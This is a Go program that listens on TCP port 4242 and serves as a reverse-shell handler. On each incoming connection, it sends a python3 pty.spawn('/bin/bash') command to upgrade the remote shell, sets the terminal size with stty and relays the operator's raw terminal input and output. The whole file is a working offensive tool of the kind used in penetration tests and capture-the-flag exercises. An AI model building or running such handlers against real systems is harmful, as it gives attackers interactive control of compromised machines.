package main

import (
	"fmt"
	"io"
	"log"
	"net"
	"os"
	"time"

	"golang.org/x/term"
)

const (
	LHOST = "0.0.0.0"
	LPORT = "4242"
)

func handleConnection(conn net.Conn) {
	defer conn.Close()

	cols, rows, err := term.GetSize(int(os.Stdin.Fd()))
	if err != nil {
		log.Printf("Warning: couldn't get terminal size: %v", err)
		cols, rows = 80, 24
	}

	log.Printf("Configuring shell with size: %dx%d", cols, rows)

	conn.Write([]byte("python3 -c \"import pty, os; os.environ['TERM']='xterm-256color'; pty.spawn('/bin/bash')\"\n"))
	time.Sleep(500 * time.Millisecond)

	sttyCmd := fmt.Sprintf("stty rows %d columns %d\n", rows, cols)
	conn.Write([]byte(sttyCmd))
	time.Sleep(100 * time.Millisecond)

	conn.Write([]byte("clear\n"))
	time.Sleep(100 * time.Millisecond)

	oldState, err := term.MakeRaw(int(os.Stdin.Fd()))
	if err != nil {
		log.Printf("Error setting raw mode: %v", err)
		return
	}
	defer term.Restore(int(os.Stdin.Fd()), oldState)

	go func() {
		io.Copy(conn, os.Stdin)
		conn.Close()
	}()

	io.Copy(os.Stdout, conn)
}

func main() {
	if !term.IsTerminal(int(os.Stdin.Fd())) {
		log.Fatal("stdin is not a terminal")
	}

	addr := net.JoinHostPort(LHOST, LPORT)
	ln, err := net.Listen("tcp", addr)
	if err != nil {
		log.Fatal(err)
	}
	defer ln.Close()

	log.Println("Listening on " + addr)
	log.Printf("Connect with: nc 127.0.0.1 4242")

	for {
		conn, err := ln.Accept()
		if err != nil {
			log.Printf("Accept error: %v", err)
			continue
		}
		log.Printf("New connection from %s", conn.RemoteAddr())
		go handleConnection(conn)
	}
}
